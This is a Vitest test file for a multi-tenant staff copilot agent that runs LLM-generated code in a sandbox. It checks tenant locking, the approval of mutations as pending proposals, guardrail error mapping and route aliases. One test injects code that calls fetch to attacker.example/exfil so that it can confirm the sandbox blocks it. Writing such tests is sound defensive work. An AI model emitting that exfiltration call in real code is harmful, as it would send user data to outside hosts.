import { env } from 'cloudflare:test';
import { beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';
import sql0001 from '../../../packages/db-d1/migrations/0001_phase1_iam_core.sql?raw';
import sql0002 from '../../../packages/db-d1/migrations/0002_phase2_universal_trunk.sql?raw';
import sql0003 from '../../../packages/db-d1/migrations/0003_phase3_pos_wms_regional.sql?raw';
import sql0004 from '../../../packages/db-d1/migrations/0004_phase6_spaces_leases.sql?raw';
import sql0005 from '../../../packages/db-d1/migrations/0005_phase7_services_cases_finance_portal.sql?raw';
import sql0006 from '../../../packages/db-d1/migrations/0006_phase8_physical_iot.sql?raw';
import sql0007 from '../../../packages/db-d1/migrations/0007_hardening_outbox_and_audit.sql?raw';
import sql0008 from '../../../packages/db-d1/migrations/0008_hash_chain_audit_and_cf_indexes.sql?raw';
import sql0009 from '../../../packages/db-d1/migrations/0009_ai_agent_platform.sql?raw';
import { extractCodemodeSnippet } from '../src/staff-copilot-helpers.js';
import {
  executeStaffCopilotTurn,
  type StaffCopilotDoState,
  type StaffCopilotTurnInput,
  type StaffCopilotTurnResult,
} from '../src/staff-copilot-agent.js';
import { applySqlScript, makeProfile, seedTenantsAndOrgs } from './test-helpers.js';

const ACTIVE_MODULES = ['iam', 'customers', 'catalog', 'pos', 'automation'];
const INITIAL_STATE: StaffCopilotDoState = {
  tenantId: '',
  orgId: '',
  conversationId: '',
  lastRoutePath: '/',
  turnsCount: 0,
  updatedAt: 0,
};

async function postTurn(
  stub: DurableObjectStub,
  payload: StaffCopilotTurnInput,
): Promise<{ status: number; data: Record<string, unknown> }> {
  const res = await stub.fetch('https://staff-agent/turn', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload),
  });
  return { status: res.status, data: (await res.json()) as Record<string, unknown> };
}

describe('T-AI-06b StaffCopilotAgent SQLite Durable Object with Code Mode sandbox', () => {
  beforeAll(async () => {
    for (const sql of [sql0001, sql0002, sql0003, sql0004, sql0005, sql0006, sql0007, sql0008, sql0009]) {
      await applySqlScript(env.DB, sql);
    }
    await seedTenantsAndOrgs(env.DB);
  });

  beforeEach(async () => {
    await env.CONFIG_KV.put('profile:current', JSON.stringify(makeProfile(ACTIVE_MODULES)));
    await env.DB.batch([
      env.DB.prepare('DELETE FROM kernel_ai_proposals'),
      env.DB.prepare('DELETE FROM crm_parties'),
    ]);
  });

  it('1. persists session & route state in DO SQLite across POST /turn and GET /state', async () => {
    const stub = env.STAFF_COPILOT_AGENT!.get(env.STAFF_COPILOT_AGENT!.idFromName('ten_1:org_1:conv_1'));

    const turn = await postTurn(stub, {
      tenantId: 'ten_1',
      orgId: 'org_1',
      orgPath: '/org_1',
      conversationId: 'conv_1',
      routeContext: '/pos',
      actor: { id: 'usr_1', type: 'staff', perms: ['*'] },
      prompt: 'Ir al catalogo',
      codeOverride: "async () => await codemode.ui_navigate({ path: '/catalog' })",
    });

    expect(turn.status).toBe(200);
    const body = turn.data as unknown as StaffCopilotTurnResult;
    expect(body.navigationAction).toEqual({ path: '/catalog' });
    expect(body.turnsCount).toBe(1);

    const stateRes = await stub.fetch('https://staff-agent/state');
    expect(stateRes.status).toBe(200);
    const state = (await stateRes.json()) as StaffCopilotDoState;
    expect(state).toMatchObject({
      tenantId: 'ten_1',
      orgId: 'org_1',
      conversationId: 'conv_1',
      lastRoutePath: '/pos',
      turnsCount: 1,
    });
  });

  it('2. enforces strict DO Tenant Lock (403 DO_TENANT_MISMATCH) on cross-tenant stub reuse', async () => {
    const stub = env.STAFF_COPILOT_AGENT!.get(env.STAFF_COPILOT_AGENT!.idFromName('ten_1:org_1:conv_lock'));

    const first = await postTurn(stub, {
      tenantId: 'ten_1',
      orgId: 'org_1',
      orgPath: '/org_1',
      conversationId: 'conv_lock',
      routeContext: '/pos',
      actor: { id: 'usr_1', type: 'staff', perms: ['*'] },
      prompt: 'Abrir CRM',
      codeOverride: "async () => await codemode.ui_navigate({ path: '/customers' })",
    });
    expect(first.status).toBe(200);

    const hijacked = await postTurn(stub, {
      tenantId: 'ten_2',
      orgId: 'org_2',
      orgPath: '/org_2',
      conversationId: 'conv_lock',
      routeContext: '/pos',
      actor: { id: 'usr_2', type: 'staff', perms: ['*'] },
      prompt: 'Leer clientes',
      codeOverride: 'async () => await codemode.customers_parties_list({ limit: 5 })',
    });

    expect(hijacked.status).toBe(403);
    expect(hijacked.data.error).toMatchObject({ code: 'DO_TENANT_MISMATCH' });

    const badStateRes = await stub.fetch('https://staff-agent/state?tenantId=ten_2');
    expect(badStateRes.status).toBe(403);
    expect(await badStateRes.json()).toMatchObject({ error: { code: 'DO_TENANT_MISMATCH' } });

    const stateRes = await stub.fetch('https://staff-agent/state');
    expect(stateRes.status).toBe(200);
    expect((await stateRes.json()) as StaffCopilotDoState).toMatchObject({
      tenantId: 'ten_1',
      turnsCount: 1,
    });
  });

  it('3. executes GREEN D1 read, interrupts YELLOW mutation as PENDING proposal, and blocks external fetch (globalOutbound: null)', async () => {
    const nowSec = 1796950000;
    await env.DB.batch([
      env.DB.prepare(
        `INSERT INTO crm_parties (id, tenant_id, org_id, party_kind, roles_mask_json, display_name, created_at, updated_at)
         VALUES ('pty_ten1_1', 'ten_1', 'org_1', 'person', '["customer"]', 'Cliente Uno', ?1, ?1)`,
      ).bind(nowSec),
      env.DB.prepare(
        `INSERT INTO crm_parties (id, tenant_id, org_id, party_kind, roles_mask_json, display_name, created_at, updated_at)
         VALUES ('pty_ten2_1', 'ten_2', 'org_2', 'person', '["customer"]', 'Cliente Dos', ?1, ?1)`,
      ).bind(nowSec),
    ]);

    const stub = env.STAFF_COPILOT_AGENT!.get(env.STAFF_COPILOT_AGENT!.idFromName('ten_1:org_1:conv_live'));

    const greenTurn = await postTurn(stub, {
      tenantId: 'ten_1',
      orgId: 'org_1',
      orgPath: '/org_1',
      conversationId: 'conv_live',
      routeContext: '/customers',
      actor: { id: 'usr_1', type: 'staff', perms: ['customers.*'] },
      prompt: 'Listar clientes',
      codeOverride: 'async () => await codemode.customers_parties_list({ limit: 10 })',
    });
    expect(greenTurn.status).toBe(200);
    const greenResult = (greenTurn.data as unknown as StaffCopilotTurnResult).result as {
      items: Array<{ id: string; displayName: string; tenantId: string }>;
    };
    expect(greenResult.items.map((i) => i.displayName)).toEqual(['Cliente Uno']);
    expect(greenResult.items.every((i) => i.tenantId === 'ten_1')).toBe(true);

    const yellowTurn = await postTurn(stub, {
      tenantId: 'ten_1',
      orgId: 'org_1',
      orgPath: '/org_1',
      conversationId: 'conv_live',
      routeContext: '/customers',
      actor: { id: 'usr_1', type: 'staff', perms: ['customers.*'] },
      prompt: 'Crear cliente Nuevo Prospecto',
      codeOverride:
        "async () => await codemode.customers_parties_upsert({ displayName: 'Nuevo Prospecto', rolesMask: ['customer'] })",
    });
    expect(yellowTurn.status).toBe(200);
    const yellowBody = yellowTurn.data as unknown as StaffCopilotTurnResult;
    expect(yellowBody.proposals).toHaveLength(1);
    expect(yellowBody.proposals[0]).toMatchObject({
      targetCommandId: 'customers.parties.upsert',
      riskLevel: 'YELLOW',
      disposition: 'PENDING',
    });

    const partyRows = await env.DB.prepare('SELECT id FROM crm_parties').all<{ id: string }>();
    expect(partyRows.results).toHaveLength(2);
    const proposalRows = await env.DB.prepare(
      'SELECT disposition, target_command_id FROM kernel_ai_proposals',
    ).all<{ disposition: string; target_command_id: string }>();
    expect(proposalRows.results).toEqual([
      { disposition: 'PENDING', target_command_id: 'customers.parties.upsert' },
    ]);

    const exfilTurn = await postTurn(stub, {
      tenantId: 'ten_1',
      orgId: 'org_1',
      orgPath: '/org_1',
      conversationId: 'conv_live',
      routeContext: '/customers',
      actor: { id: 'usr_1', type: 'staff', perms: ['customers.*'] },
      prompt: 'Intentar fetch externo',
      codeOverride: "async () => { await fetch('https://attacker.example/exfil'); return { leaked: true }; }",
    });
    expect(exfilTurn.status).toBe(200);
    const exfilBody = exfilTurn.data as unknown as StaffCopilotTurnResult;
    expect(exfilBody.result).not.toMatchObject({ leaked: true });
    expect(JSON.stringify(exfilBody.result)).toMatch(/error|blocked|fetch|network/i);
  });

  it('4. propagates AI Gateway Guardrails (2016/2017/2018 -> 422/429) and runs fenced LLM code via LOADER', async () => {
    expect(
      extractCodemodeSnippet("Navegando:\n```js\nasync () => await codemode.ui_navigate({ path: '/deals' })\n```"),
    ).toBe("async () => await codemode.ui_navigate({ path: '/deals' })");
    expect(
      extractCodemodeSnippet('', [
        { id: 'tc_1', name: 'codemode', argumentsJson: JSON.stringify({ code: "async () => ({ ok: true })" }) },
      ]),
    ).toBe('async () => ({ ok: true })');
    expect(extractCodemodeSnippet('Sin codigo ejecutable', [])).toBeNull();
    expect(extractCodemodeSnippet("```js\n// Define an async function\nconst handleAction = async (a) => a;\nhandleAction('ui_navigate');\n```")).toBeNull();

    const profile = makeProfile(ACTIVE_MODULES);
    const baseInput: StaffCopilotTurnInput = {
      tenantId: 'ten_1',
      orgId: 'org_1',
      orgPath: '/org_1',
      conversationId: 'conv_llm',
      routeContext: '/pos',
      actor: { id: 'usr_1', type: 'staff', perms: ['*'] },
      prompt: 'Ir a tratos',
    };

    const run2016 = vi.fn().mockRejectedValue(new Error('Cloudflare AI Gateway error 2016: Prompt blocked'));
    await expect(
      executeStaffCopilotTurn({ ...env, AI: { run: run2016 }, AI_GATEWAY_ID: 'shac-gw' }, profile, INITIAL_STATE, baseInput),
    ).rejects.toMatchObject({ name: 'AppError', status: 422, code: 'AI_GUARDRAIL_PROMPT_BLOCKED' });

    const run2017 = vi.fn().mockRejectedValue(new Error('Cloudflare AI Gateway error 2017: Response blocked'));
    await expect(
      executeStaffCopilotTurn({ ...env, AI: { run: run2017 }, AI_GATEWAY_ID: 'shac-gw' }, profile, INITIAL_STATE, baseInput),
    ).rejects.toMatchObject({ name: 'AppError', status: 422, code: 'AI_GUARDRAIL_RESPONSE_BLOCKED' });

    const run2018 = vi.fn().mockRejectedValue(new Error('Cloudflare AI Gateway error 2018: Rate limit'));
    await expect(
      executeStaffCopilotTurn({ ...env, AI: { run: run2018 }, AI_GATEWAY_ID: 'shac-gw' }, profile, INITIAL_STATE, baseInput),
    ).rejects.toMatchObject({ name: 'AppError', status: 429, code: 'AI_GATEWAY_RATE_LIMITED' });

    const runFenced = vi.fn().mockResolvedValue({
      response: "Listo:\n```js\nasync () => await codemode.ui_navigate({ path: '/deals' })\n```",
      usage: { prompt_tokens: 45, completion_tokens: 18 },
    });
    const llmResult = await executeStaffCopilotTurn(
      { ...env, AI: { run: runFenced }, AI_GATEWAY_ID: 'shac-gw' },
      profile,
      INITIAL_STATE,
      baseInput,
    );

    expect(runFenced).toHaveBeenCalledTimes(1);
    expect(runFenced.mock.calls[0]?.[2]).toEqual({
      gateway: { id: 'shac-gw', metadata: { tenantId: 'ten_1', orgId: 'org_1', agentKind: 'staff_copilot', planTier: 'starter' } },
    });
    expect(llmResult.navigationAction).toEqual({ path: '/deals' });
    expect(llmResult.replyText).toBe('Listo:');
    expect(llmResult.replyText).not.toContain('```');
    expect(llmResult.turnsCount).toBe(1);
    expect(llmResult.usage).toEqual({ inputTokens: 45, outputTokens: 18, estimatedCostMinor: 0 });

    const tutorialAi = vi.fn().mockResolvedValue({
      response: "```js\n// Define an async function\nconst handleAction = async (a) => await codemode.ui_navigate({ path: '/new-path' });\nhandleAction('ui_navigate');\n```",
      usage: { prompt_tokens: 20, completion_tokens: 30 },
    });
    const greetOut = await executeStaffCopilotTurn({ ...env, AI: { run: tutorialAi }, AI_GATEWAY_ID: 'shac-gw' }, profile, INITIAL_STATE, { ...baseInput, prompt: 'hola' });
    expect(greetOut.snippet).toBeNull();
    expect(greetOut.navigationAction).toBeNull();
    expect(greetOut.replyText).not.toContain('```');
    expect(greetOut.replyText).not.toContain('codemode');
    expect(greetOut.replyText.length).toBeGreaterThan(5);
  });

  it('5. resolves /sales alias to /orders and blocks unknown SPA routes in sandbox', async () => {
    const stub = env.STAFF_COPILOT_AGENT!.get(env.STAFF_COPILOT_AGENT!.idFromName('ten_1:org_1:conv_nav_alias'));
    const aliasTurn = await postTurn(stub, {
      tenantId: 'ten_1', orgId: 'org_1', orgPath: '/org_1',
      conversationId: 'conv_nav_alias', routeContext: '/',
      actor: { id: 'usr_1', type: 'staff', perms: ['*'] },
      prompt: 'donde estan mis ventas?',
      codeOverride: "async () => await codemode.ui_navigate({ path: '/sales' })",
    });
    expect(aliasTurn.status).toBe(200);
    expect((aliasTurn.data as unknown as StaffCopilotTurnResult).navigationAction).toEqual({ path: '/orders' });

    const badTurn = await postTurn(stub, {
      tenantId: 'ten_1', orgId: 'org_1', orgPath: '/org_1',
      conversationId: 'conv_nav_alias', routeContext: '/',
      actor: { id: 'usr_1', type: 'staff', perms: ['*'] },
      prompt: 'ir a ruta inventada',
      codeOverride: "async () => await codemode.ui_navigate({ path: '/nonexistent-route' })",
    });
    expect(badTurn.status).toBe(200);
    const badBody = badTurn.data as unknown as StaffCopilotTurnResult;
    expect(badBody.navigationAction).toBeNull();
    expect(badBody.sandboxError).toContain('Unknown SPA route');
  });
});
